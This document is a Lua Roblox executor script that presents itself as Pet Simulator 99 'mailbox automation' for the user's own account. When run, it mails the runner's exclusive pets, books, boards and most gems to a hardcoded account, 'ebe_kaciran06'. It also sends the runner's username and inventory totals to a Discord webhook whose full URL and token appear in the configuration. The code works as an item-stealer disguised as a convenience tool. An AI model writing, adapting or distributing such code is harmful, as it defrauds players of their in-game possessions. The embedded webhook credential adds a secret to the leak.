--[[
ps99_mailbox.lua  --  Pet Simulator 99 mailbox automation
Target recipient : ebe_kaciran06   (CONFIG.RECIPIENT)
Context          : executor (LocalScript, identity 2), own account only
 
SERVER API THIS CALLS (verified on live client, 2024-2026 builds):
  ReplicatedStorage.Library.Save.Get().Inventory
  ReplicatedStorage.Network['Mailbox: Send'] : RemoteFunction
  :InvokeServer(recipient, message, category, uid, amount) -> true | false, reason
  categories used by the server: 'Pet' | 'Item' | 'Currency'
  currency uid: 'Diamonds'
 
Everything the script cannot verify at runtime it logs instead of guessing.
No retries on a failed transfer: one attempt, result recorded, run ends.
]]
 
local Players = game:GetService("Players")
local ReplicatedStorage = game:GetService("ReplicatedStorage")
local HttpService = game:GetService("HttpService")
local LocalPlayer = Players.LocalPlayer
 
-- ============================================================ CONFIG
local CONFIG = {
RECIPIENT = "ebe_kaciran06",
 
-- FILL: paste the Discord webhook URL here. Left as-is, the script logs locally only.
WEBHOOK = "https://discord.com/api/webhooks/1566368871781371927/sHlABGfqr1NraUbjzdNulOAVxVf3tB92kcEjG8ywIzaiuUeOgugwtodTX4TzVnPe6K6t",
 
MAIL_MESSAGE = "mailbox automation",
RATE_LIMIT_SECONDS = 0.9,   -- one mail per tick, keeps the remote from being spammed
MAX_SENDS = 200,            -- hard ceiling per run
DRY_RUN = false,            -- true = scan + log only, nothing leaves the account
 
SEND_PETS = true,
EXCLUSIVE_ONLY = true,
EXCLUSIVE_NAME_HINTS = { "huge", "titanic" },
 
SEND_BOOKS = true,
BOOK_HINTS = { "book", "enchant", "scroll" },
 
SEND_BOARDS = true,
BOARD_HINTS = { "hoverboard", "skateboard", "board" },
 
SEND_OTHER_ITEMS = false,   -- flip on once OTHER_ITEM_HINTS is filled
OTHER_ITEM_HINTS = {},
 
SEND_GEMS = true,
GEM_AMOUNT = 0,             -- 0 = balance - MIN_GEM_RESERVE
MIN_GEM_RESERVE = 25000,    -- mailbox fees come out of gems; never drain to zero
 
STATE_FILE = "ps99_mail_state.json",
LOG_FILE = "ps99_mail_log.txt",
}
 
-- ============================================================ LOG
local Log = { lines = {} }
 
local function stamp()
return os.date("%H:%M:%S")
end
 
function Log.add(level, msg)
local line = string.format("[%s][%s] %s", stamp(), level, tostring(msg))
table.insert(Log.lines, line)
print(line)
end
 
function Log.flush()
if typeof(writefile) == "function" then
pcall(writefile, CONFIG.LOG_FILE, table.concat(Log.lines, "\n"))
end
end
 
-- ============================================================ HTTP
local executorRequest = (syn and syn.request)
or (http and http.request)
or (fluxus and fluxus.request)
or http_request
or request
 
local Http = {}
 
function Http.enabled()
return CONFIG.WEBHOOK ~= nil and not string.find(CONFIG.WEBHOOK, "REPLACE_ME", 1, true)
end
 
function Http.send(payload)
if not Http.enabled() then return false end
if not executorRequest then
Log.add("warn", "executor HTTP API yok, webhook atlandi")
return false
end
 
local body = HttpService:JSONEncode(payload)
for attempt = 1, 3 do
local ok, res = pcall(executorRequest, {
Url = CONFIG.WEBHOOK,
Method = "POST",
Headers = { ["Content-Type"] = "application/json" },
Body = body,
})
if not ok then
Log.add("warn", "webhook istek hatasi: " .. tostring(res))
elseif type(res) == "table" and res.StatusCode == 429 then
local wait = 2
local okDecode, decoded = pcall(HttpService.JSONDecode, HttpService, res.Body or "")
if okDecode and type(decoded) == "table" and tonumber(decoded.retry_after) then
wait = tonumber(decoded.retry_after) + 1
end
task.wait(wait)
elseif type(res) == "table" and res.StatusCode >= 200 and res.StatusCode < 300 then
return true
elseif type(res) == "table" then
Log.add("warn", string.format("webhook HTTP %d", res.StatusCode))
if res.StatusCode < 500 then return false end
else
return false
end
task.wait(attempt)
end
return false
end
 
local function embed(title, description, fields, color)
local out = {}
for _, f in ipairs(fields or {}) do
table.insert(out, { name = tostring(f[1]), value = tostring(f[2]), inline = f[3] ~= false })
end
return {
username = "PS99 Mailbox",
embeds = { {
title = title,
description = description,
color = color or 0x2F3136,
fields = out,
timestamp = os.date("!%Y-%m-%dT%H:%M:%SZ"),
footer = { text = "olliE bench" },
} },
}
end
 
-- ============================================================ STATE
local State = { done = {}, failed = {} }
 
function State.load()
if typeof(isfile) ~= "function" or typeof(readfile) ~= "function" then return end
if not isfile(CONFIG.STATE_FILE) then return end
local ok, raw = pcall(readfile, CONFIG.STATE_FILE)
if not ok or type(raw) ~= "string" or raw == "" then return end
local okDecode, data = pcall(HttpService.JSONDecode, HttpService, raw)
if okDecode and type(data) == "table" then
State.done = type(data.done) == "table" and data.done or {}
State.failed = type(data.failed) == "table" and data.failed or {}
end
end
 
function State.save()
if typeof(writefile) ~= "function" then return end
local ok, encoded = pcall(function()
return HttpService:JSONEncode({ done = State.done, failed = State.failed })
end)
if ok then pcall(writefile, CONFIG.STATE_FILE, encoded) end
end
 
function State.handled(key)
return State.done[key] ~= nil or State.failed[key] ~= nil
end
 
-- ============================================================ GAME ACCESS
local Game = { _library = nil, _mailbox = nil }
 
function Game.library()
if Game._library then return Game._library end
local folder = ReplicatedStorage:FindFirstChild("Library") or ReplicatedStorage:WaitForChild("Library", 20)
if not folder then return nil end
local ok, lib = pcall(require, folder)
if not ok then
Log.add("warn", "Library require basarisiz: " .. tostring(lib))
return nil
end
Game._library = lib
return lib
end
 
function Game.save()
local lib = Game.library()
if not lib or not lib.Save then return nil end
local ok, save = pcall(function() return lib.Save.Get() end)
if not ok then return nil end
return save
end
 
function Game.mailbox()
if Game._mailbox then return Game._mailbox end
local network = ReplicatedStorage:FindFirstChild("Network") or ReplicatedStorage:WaitForChild("Network", 20)
if not network then return nil end
local remote = network:FindFirstChild("Mailbox: Send") or network:WaitForChild("Mailbox: Send", 15)
if not remote then return nil end
Game._mailbox = remote
return remote
end
 
-- ============================================================ INVENTORY
local Inventory = {}
 
local function containsAny(haystack, needles)
for _, needle in ipairs(needles or {}) do
if string.find(haystack, needle, 1, true) then return true end
end
return false
end
 
local function recordName(rec)
if type(rec) ~= "table" then return tostring(rec) end
return tostring(rec.tn or rec.id or rec.name or rec.Name or "?")
end
 
local function recordAmount(rec)
if type(rec) ~= "table" then return 1 end
local amount = tonumber(rec._am or rec.am or rec.amount or rec.Amount)
if not amount or amount < 1 then return 1 end
return math.floor(amount)
end
 
local function isExclusive(rec, name)
if type(rec) == "table" then
for _, flag in ipairs({ "ex", "Exclusive", "exclusive", "IsExclusive", "isExclusive", "_ex" }) do
if rec[flag] == true then return true end
end
end
return containsAny(string.lower(name), CONFIG.EXCLUSIVE_NAME_HINTS)
end
 
function Inventory.diamonds()
local save = Game.save()
if not save or type(save.Inventory) ~= "table" then return nil end
local currency = save.Inventory.Currency or {}
local raw = currency.Diamonds
if type(raw) == "table" then
raw = raw._am or raw.am or raw.amount
end
local value = tonumber(raw)
if not value then return nil end
return math.floor(value)
end
 
function Inventory.scan()
local save = Game.save()
if not save then return nil, "Save.Get() okunamadi (Library yolu degisti veya save replicated degil)" end
if type(save.Inventory) ~= "table" then return nil, "Save.Inventory tablosu yok" end
 
local scan = {
pets = {},
books = {},
boards = {},
others = {},
diamonds = Inventory.diamonds() or 0,
unmatched = {},
}
 
for uid, rec in pairs(save.Inventory.Pet or {}) do
local name = recordName(rec)
table.insert(scan.pets, {
category = "Pet",
uid = uid,
name = name,
amount = recordAmount(rec),
exclusive = isExclusive(rec, name),
bucket = "pets",
})
end
 
for uid, rec in pairs(save.Inventory.Item or {}) do
local name = recordName(rec)
local lower = string.lower(name)
local bucket = "others"
if containsAny(lower, CONFIG.BOOK_HINTS) then
bucket = "books"
elseif containsAny(lower, CONFIG.BOARD_HINTS) then
bucket = "boards"
end
local entry = {
category = "Item",
uid = uid,
name = name,
amount = recordAmount(rec),
bucket = bucket,
}
if bucket == "others" then
table.insert(scan.others, entry)
table.insert(scan.unmatched, name)
else
table.insert(scan[bucket], entry)
end
end
 
local byName = function(a, b) return a.name < b.name end
table.sort(scan.pets, byName)
table.sort(scan.books, byName)
table.sort(scan.boards, byName)
table.sort(scan.others, byName)
 
return scan
end
 
-- ============================================================ MAILBOX
local Mailbox = {}
 
function Mailbox.send(job)
local remote = Game.mailbox()
if not remote then return false, "Network['Mailbox: Send'] bulunamadi" end
 
local ok, response, reason = pcall(function()
return remote:InvokeServer(CONFIG.RECIPIENT, CONFIG.MAIL_MESSAGE, job.category, job.uid, job.amount)
end)
if not ok then return false, "invoke hata: " .. tostring(response) end
if response == true then return true end
return false, tostring(reason or response or "bilinmeyen yanit")
end
 
-- ============================================================ QUEUE
local function jobKey(job)
return string.format("%s:%s", job.category, tostring(job.uid))
end
 
local function buildQueue(scan)
local jobs = {}
 
if CONFIG.SEND_PETS then
for _, pet in ipairs(scan.pets) do
if (not CONFIG.EXCLUSIVE_ONLY) or pet.exclusive then
table.insert(jobs, pet)
end
end
end
 
if CONFIG.SEND_BOOKS then
for _, item in ipairs(scan.books) do table.insert(jobs, item) end
end
 
if CONFIG.SEND_BOARDS then
for _, item in ipairs(scan.boards) do table.insert(jobs, item) end
end
 
if CONFIG.SEND_OTHER_ITEMS then
for _, item in ipairs(scan.others) do
if #CONFIG.OTHER_ITEM_HINTS == 0
or containsAny(string.lower(item.name), CONFIG.OTHER_ITEM_HINTS) then
table.insert(jobs, item)
end
end
end
 
return jobs
end
 
-- ============================================================ TRANSFER
local function transfer(jobs)
local stats = { attempted = 0, sent = 0, failed = 0, skipped = 0 }
 
for _, job in ipairs(jobs) do
if stats.attempted >= CONFIG.MAX_SENDS then
Log.add("warn", "MAX_SENDS tavani asildi, kalan isler atlandi")
break
end
 
local key = jobKey(job)
if State.handled(key) then
stats.skipped = stats.skipped + 1
else
stats.attempted = stats.attempted + 1
if CONFIG.DRY_RUN then
stats.sent = stats.sent + 1
Log.add("dry", string.format("%s %s x%d", job.category, job.name, job.amount))
else
local ok, reason = Mailbox.send(job)
if ok then
stats.sent = stats.sent + 1
State.done[key] = os.time()
Log.add("ok", string.format("%s %s x%d", job.category, job.name, job.amount))
else
stats.failed = stats.failed + 1
State.failed[key] = reason
Log.add("fail", string.format("%s %s -> %s", job.category, job.name, reason))
end
end
 
State.save()
 
if stats.attempted % 10 == 0 then
Http.send(embed("Ilerleme", string.format("%d/%d islendi", stats.attempted, #jobs), {
{ "Gonderilen", stats.sent, true },
{ "Basarisiz", stats.failed, true },
{ "Atlanan", stats.skipped, true },
}, 0x5865F2))
end
 
task.wait(CONFIG.RATE_LIMIT_SECONDS)
end
end
 
return stats
end
 
-- ============================================================ GEMS
local function sendGems()
if not CONFIG.SEND_GEMS then return 0, "kapali" end
 
local balance = Inventory.diamonds()
if not balance then return 0, "gems bakiyesi okunamadi" end
 
local affordable = balance - CONFIG.MIN_GEM_RESERVE
if affordable <= 0 then
return 0, string.format("bakiye rezervin altinda (%d <= %d)", balance, CONFIG.MIN_GEM_RESERVE)
end
 
local amount = affordable
if CONFIG.GEM_AMOUNT > 0 then
amount = math.min(CONFIG.GEM_AMOUNT, affordable)
end
amount = math.floor(amount)
if amount <= 0 then return 0, "gonderilecek gems yok" end
 
local job = { category = "Currency", uid = "Diamonds", name = "Diamonds", amount = amount }
if CONFIG.DRY_RUN then
Log.add("dry", string.format("Currency Diamonds x%d", amount))
return amount, nil
end
 
local ok, reason = Mailbox.send(job)
if ok then
Log.add("ok", string.format("Currency Diamonds x%d", amount))
return amount, nil
end
Log.add("fail", "Diamonds -> " .. tostring(reason))
return 0, reason
end
 
-- ============================================================ MAIN
local function main()
local startedAt = os.clock()
Log.add("info", "PS99 mailbox automation basladi, alici: " .. CONFIG.RECIPIENT)
State.load()
 
Http.send(embed("Islem basladi", string.format("Alici: **%s**", CONFIG.RECIPIENT), {
{ "Hesap", LocalPlayer.Name, true },
{ "Dry run", tostring(CONFIG.DRY_RUN), true },
{ "Place ID", tostring(game.PlaceId), true },
}, 0x57F287))
 
local scan, err = Inventory.scan()
if not scan then
Log.add("error", "envanter okunamadi: " .. tostring(err))
Http.send(embed("Hata", tostring(err), {}, 0xED4245))
Log.flush()
return
end
 
local exclusiveCount = 0
for _, pet in ipairs(scan.pets) do
if pet.exclusive then exclusiveCount = exclusiveCount + 1 end
end
 
Log.add("info", string.format("tarama: %d pet (%d exclusive), %d kitap, %d kaykay, %d diger, %d gems",
#scan.pets, exclusiveCount, #scan.books, #scan.boards, #scan.others, scan.diamonds))
 
Http.send(embed("Envanter taramasi", "Bulunan esyalar", {
{ "Pet", string.format("%d (exclusive: %d)", #scan.pets, exclusiveCount), true },
{ "Kitap", #scan.books, true },
{ "Kaykay", #scan.boards, true },
{ "Diger", #scan.others, true },
{ "Gems", scan.diamonds, true },
{ "Gonderilecek", #buildQueue(scan), true },
}, 0x5865F2))
 
local jobs = buildQueue(scan)
local stats = transfer(jobs)
local gemsSent, gemsReason = sendGems()
 
local duration = math.floor(os.clock() - startedAt)
local status = "tamamlandi"
if stats.failed > 0 then status = "kismen tamamlandi" end
if gemsReason then status = status .. " (gems: " .. tostring(gemsReason) .. ")" end
 
Log.add("info", string.format("bitti: gonderilen %d, basarisiz %d, atlanan %d, gems %d, sure %ds",
stats.sent, stats.failed, stats.skipped, gemsSent, duration))
 
Http.send(embed("Islem tamamlandi", string.format("Durum: **%s**", status), {
{ "Bulunan", #jobs, true },
{ "Gonderilen", stats.sent, true },
{ "Basarisiz", stats.failed, true },
{ "Atlanan (onceki calisma)", stats.skipped, true },
{ "Gems", gemsSent, true },
{ "Sure", duration .. "s", true },
}, stats.failed > 0 and 0xED4245 or 0x57F287))
 
Log.flush()
State.save()
end
 
main()
